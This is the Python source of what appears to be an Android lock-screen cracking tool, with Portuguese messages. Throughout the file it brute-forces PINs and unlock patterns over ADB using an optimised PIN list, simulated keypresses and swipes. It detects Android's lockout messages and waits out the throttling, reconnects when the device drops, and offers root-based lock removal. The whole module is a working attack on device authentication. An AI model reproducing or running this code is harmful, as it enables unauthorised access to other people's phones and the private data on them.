import os
import queue
import re
import sys
import threading
import time
from dataclasses import dataclass, field
from typing import Callable, List, Optional

from .adb_manager import AdbManager, DeviceInfo
from .patterns import PATTERN_SET, pattern_to_points


def resource_path(relative: str) -> str:
    if getattr(sys, "frozen", False):
        base = getattr(sys, "_MEIPASS", os.path.dirname(sys.executable))
        alt = os.path.dirname(sys.executable)
        for b in (base, alt, os.path.dirname(base)):
            p = os.path.join(b, relative)
            if os.path.isfile(p):
                return p
        return os.path.join(base, relative)
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    return os.path.join(root, relative)


@dataclass
class Progress:
    attempts: int = 0
    total: int = 0
    current: str = ""
    cooldown_remaining: float = 0.0
    elapsed: float = 0.0
    status: str = ""


@dataclass
class CrackResult:
    success: bool = False
    pin: Optional[str] = None
    message: str = ""
    attempts: int = 0


@dataclass
class Profile:
    name: str = "Padrao"
    delay_between_keys: float = 0.08
    delay_before_each_pin: float = 0.08
    digit_delay: float = 0.05
    cooldown_after_attempts: int = 5
    cooldown_seconds: int = 30
    cooldown_seconds_late: int = 60
    late_attempt_threshold: int = 41
    keys_before_start: str = "enter"


PROFILES = {
    "Padrao": Profile("Padrao"),
    "Samsung": Profile("Samsung", delay_between_keys=0.12, digit_delay=0.07),
    "Xiaomi": Profile("Xiaomi", delay_between_keys=0.1, digit_delay=0.06),
    "Motorola": Profile("Motorola", delay_between_keys=0.08, digit_delay=0.05),
}

LOCKOUT_MARKERS = (
    "segundos", "second", "minut", "aguarde", "aguard", "wait a", "waiting",
    "moment", "mais tarde", "later", "demasiad", "too many", "bloquead",
    "tente novamente em", "try again in", "espera de", "tempo de espera",
    "wait until", "esperar", "aguarde",
)


def load_pin_list(length: int) -> List[str]:
    path = resource_path(f"optimised-pin-length-{length}.txt")
    pins: List[str] = []
    if os.path.isfile(path):
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            for line in f:
                p = line.strip()
                if len(p) == length and p.isdigit():
                    pins.append(p)
    if not pins:
        pins = [str(i).zfill(length) for i in range(10 ** length)]
    seen = set()
    ordered: List[str] = []
    for p in pins:
        if p not in seen:
            seen.add(p)
            ordered.append(p)
    for i in range(10 ** length):
        p = str(i).zfill(length)
        if p not in seen:
            ordered.append(p)
    return ordered


class Cracker:
    def __init__(self, adb: AdbManager):
        self.adb = adb
        self._thread: Optional[threading.Thread] = None
        self._stop = threading.Event()
        self.events: "queue.Queue" = queue.Queue()
        self.progress = Progress()
        self.result: Optional[CrackResult] = None

    @property
    def running(self) -> bool:
        return self._thread is not None and self._thread.is_alive()

    def _emit(self, kind: str, message: str):
        self.events.put((kind, message))

    def start_pin(self, device: DeviceInfo, length: int, profile: Profile, pins: Optional[List[str]] = None):
        items = pins if pins else load_pin_list(length)
        return self._start(device, items, profile, mode="pin")

    def start_pattern(self, device: DeviceInfo, profile: Profile):
        return self._start(device, list(PATTERN_SET), profile, mode="pattern")

    def _start(self, device: DeviceInfo, items: List[str], profile: Profile, mode: str):
        if self.running:
            return False
        self._stop.clear()
        self.result = None
        self.progress = Progress(total=len(items), status="iniciar")
        self.events = queue.Queue()
        self._thread = threading.Thread(
            target=self._run, args=(device, items, profile, mode), daemon=True
        )
        self._thread.start()
        return True

    def stop(self):
        self._stop.set()

    def _cooldown_for(self, attempts: int, profile: Profile) -> float:
        if attempts < profile.cooldown_after_attempts:
            return 0.0
        if attempts < 11:
            return float(profile.cooldown_seconds) if attempts % profile.cooldown_after_attempts == 0 else 0.0
        if attempts < profile.late_attempt_threshold:
            return float(profile.cooldown_seconds)
        return float(profile.cooldown_seconds_late)

    def _run(self, device: DeviceInfo, items: List[str], profile: Profile, mode: str):
        serial = device.serial
        started = time.time()
        attempts = 0
        fail_count = 0
        locked_streak = 0

        self._emit("info", f"A preparar ({mode}) em {device.brand} {device.model}...")
        self.adb.wake(serial)
        time.sleep(0.4)

        if mode == "pin":
            # Abre o bouncer uma vez para detetar lockout inicial do Android
            w, h = self._screen_wh(serial)
            x = w // 2
            self.adb.swipe(serial, x, int(h * 0.99), x, int(h * 0.46), 120)
            time.sleep(0.3)
            visible, lockout, raw = self._read_ui(serial)
            if lockout:
                self._wait_lockout(serial, raw)

        i = 0
        wrong_count = 0
        while i < len(items) and not self._stop.is_set():
            item = items[i]

            if not self.adb.is_authorized_shell(serial):
                self._emit("warn", "Telemóvel desconectado ou não autorizado - a aguardar...")
                self.progress.status = "aguardar ligacao"
                waited = 0
                while not self._stop.is_set() and waited < 3600:
                    time.sleep(2)
                    waited += 2
                    devs = self.adb.list_devices()
                    match = next((d for d in devs if d.serial == serial), None)
                    if match and match.state == "device":
                        self._emit("info", "Telemóvel reconectado. A retomar...")
                        self.adb.wake(serial)
                        time.sleep(0.5)
                        break
                else:
                    if self._stop.is_set():
                        break
                    self.result = CrackResult(False, None, "Telemóvel não voltou a ligar.", attempts)
                    self._emit("error", self.result.message)
                    return
                continue

            self.progress.status = "a tentar"
            self.progress.current = item
            self.progress.attempts = attempts
            self.progress.elapsed = time.time() - started
            self.progress.total = len(items)

            if mode == "pin":
                # Nas primeiras tentativas nao ha lockout - poupa o dump uiautomator (~2.7s).
                # Verificacao obrigatoria a partir da5a falha e de5 em5 tentativas (rede de seguranca).
                check_lock = wrong_count >= 4 or (attempts > 0 and attempts % 5 == 0)
                ok = self._try_pin(serial, item, profile, check_lockout=check_lock)
            else:
                ok = self._try_pattern(serial, item)

            attempts += 1
            self.progress.attempts = attempts

            if not ok:
                fail_count += 1
                self._emit("warn", f"Falha ao enviar tentativa {attempts} ({item})")
                if fail_count >= 15:
                    self.result = CrackResult(False, None, "Demasiados erros de comunicação ADB.", attempts)
                    self._emit("error", self.result.message)
                    return
                time.sleep(0.5)
                continue
            fail_count = 0

            self._emit("try", f"Tentativa {attempts}/{len(items)}: {item}")
            time.sleep(profile.delay_between_keys)

            locked, confirmed = self.adb.unlock_check_fast(serial)
            if confirmed:
                time.sleep(0.3)
                locked2, confirmed2 = self.adb.unlock_check_fast(serial)
                if confirmed2:
                    self.result = CrackResult(True, item, f"Desbloqueado! PIN/Padrão: {item}", attempts)
                    self.progress.status = "sucesso"
                    self._emit("success", self.result.message)
                    return
                locked = locked2
            if locked is True:
                locked_streak = 0
                wrong_count += 1
            else:
                locked_streak += 1
                wrong_count = 0

            i += 1

        if self._stop.is_set():
            self.result = CrackResult(False, None, "Parado pelo utilizador.", attempts)
            self.progress.status = "parado"
            self._emit("warn", self.result.message)
        else:
            self.result = CrackResult(False, None, "Lista esgotada sem sucesso.", attempts)
            self.progress.status = "terminado"
            self._emit("error", self.result.message)

    def _read_ui(self, serial: str):
        """Devolve (bouncer_visivel, bloqueio_ativo, texto) - dump+cat numa unica chamada."""
        code, out = self.adb.shell(
            serial, "uiautomator dump /sdcard/_ui.xml && cat /sdcard/_ui.xml"
        )
        if code != 0 or not out:
            return False, False, ""
        # remove a linha de sucesso do dump, fica so o XML
        xml = out.split("\n", 1)[1] if out.startswith("UI hierchary") else out
        low = xml.lower()
        visible = any(
            m in low
            for m in (
                "keyguard_pin", "lock_digital_view", "keyguard_password_view",
                "keyguard_pattern_view", "simplesixlockview",
            )
        )
        lockout = any(m in low for m in LOCKOUT_MARKERS)
        return visible, lockout, xml

    def _parse_lockout_wait(self, raw: str) -> float:
        m = re.search(r"(\d+)\s*(?:segundo|second|s\b)", raw, re.IGNORECASE)
        if m:
            return min(float(m.group(1)) + 1.0, 65.0)
        m = re.search(r"(\d+)\s*min", raw, re.IGNORECASE)
        if m:
            return min(float(m.group(1)) * 60.0 + 1.0, 120.0)
        return 5.0

    def _bouncer_visible(self, serial: str) -> bool:
        visible, _, _ = self._read_ui(serial)
        return visible

    def _show_pin_pad(self, serial: str):
        w, h = self._screen_wh(serial)
        x = w // 2
        for _ in range(3):
            if self._bouncer_visible(serial):
                return True
            self.adb.swipe(serial, x, int(h * 0.99), x, int(h * 0.46), 120)
            time.sleep(0.3)
        return self._bouncer_visible(serial)

    def _screen_wh(self, serial: str) -> tuple:
        if not hasattr(self, "_wh_cache") or self._wh_cache is None:
            self._wh_cache = self.adb.screen_size(serial)
        return self._wh_cache

    def _screen_awake(self, serial: str) -> bool:
        code, out = self.adb.shell(serial, "dumpsys power | grep -E 'mWakefulness=|Display Power'")
        if code != 0 or not out:
            return True
        return "Awake" in out or "state=ON" in out

    def _wait_lockout(self, serial: str, raw: str) -> bool:
        """Espera o bloqueio temporario do Android terminar. Devolve True se limpo."""
        waited = 0.0
        w, h = self._screen_wh(serial)
        x = w // 2
        while waited < 150 and not self._stop.is_set():
            if waited > 0:
                _, lockout, raw = self._read_ui(serial)
                if not lockout:
                    return True
            wait = self._parse_lockout_wait(raw or "")
            self.progress.cooldown_remaining = wait
            self.progress.status = f"bloqueio Android - espera {int(wait)}s"
            self._emit("info", f"Bloqueio temporário do Android - a esperar {int(wait)}s...")
            end = time.time() + wait
            while time.time() < end and not self._stop.is_set():
                self.progress.cooldown_remaining = max(0.0, end - time.time())
                time.sleep(0.5)
            self.progress.cooldown_remaining = 0.0
            waited += wait
            if self._stop.is_set():
                return False
            self.adb.shell_args(serial, ["input", "keyevent", "224"])
            time.sleep(0.2)
            self.adb.swipe(serial, x, int(h * 0.99), x, int(h * 0.46), 120)
            time.sleep(0.25)
        return False

    def _try_pin(self, serial: str, pin: str, profile: Profile, check_lockout: bool = False) -> bool:
        digits = [7 + int(ch) for ch in pin if ch.isdigit()]
        if not digits:
            return False

        # Evita keyevent de wake se o ecra ja esta ligado (~0.9s poupados)
        if not self._screen_awake(serial):
            code, _ = self.adb.shell_args(serial, ["input", "keyevent", "4", "224"])
            if code != 0:
                return False
            time.sleep(0.15)

        w, h = self._screen_wh(serial)
        x = w // 2
        self.adb.swipe(serial, x, int(h * 0.99), x, int(h * 0.46), 120)
        time.sleep(0.25)

        if check_lockout:
            visible, lockout, raw = self._read_ui(serial)
            if lockout:
                if not self._wait_lockout(serial, raw):
                    return False
                visible, lockout, raw = self._read_ui(serial)
                if lockout:
                    return False
            if not visible:
                # tenta de novo abrir o bouncer
                self.adb.swipe(serial, x, int(h * 0.99), x, int(h * 0.46), 120)
                time.sleep(0.3)
                visible, lockout, raw = self._read_ui(serial)
                if not visible or lockout:
                    return False

        # digitos + ENTER numa unica chamada ADB
        code, _ = self.adb.input_keyevents(serial, digits + [66])
        if code != 0:
            return False
        time.sleep(profile.digit_delay + profile.delay_before_each_pin)
        return True

    def _try_pattern(self, serial: str, pattern: str) -> bool:
        self.adb.keyevent(serial, 224)
        time.sleep(0.2)
        w, h = self.adb.screen_size(serial)
        pts = pattern_to_points(pattern, w, h)
        if len(pts) < 2:
            return False
        x0, y0 = pts[0]
        code, _ = self.adb.motionevent(serial, "DOWN", x0, y0)
        if code != 0:
            code, _ = self.adb.swipe(serial, pts[0][0], pts[0][1], pts[-1][0], pts[-1][1], 400)
            return code == 0
        time.sleep(0.05)
        for x, y in pts[1:]:
            self.adb.motionevent(serial, "MOVE", x, y)
            time.sleep(0.05)
        self.adb.motionevent(serial, "UP", pts[-1][0], pts[-1][1])
        return True

    def remove_lock_via_root(self, device: DeviceInfo) -> CrackResult:
        ok, msg = self.adb.remove_lock_root(device.serial)
        if ok:
            self._emit("success", msg + " (vai reiniciar sem senha)")
            return CrackResult(True, None, msg)
        self._emit("error", "Remoção root falhou: " + msg)
        return CrackResult(False, None, msg)

    def drain_events(self) -> List[tuple]:
        out = []
        try:
            while True:
                out.append(self.events.get_nowait())
        except queue.Empty:
            pass
        return out
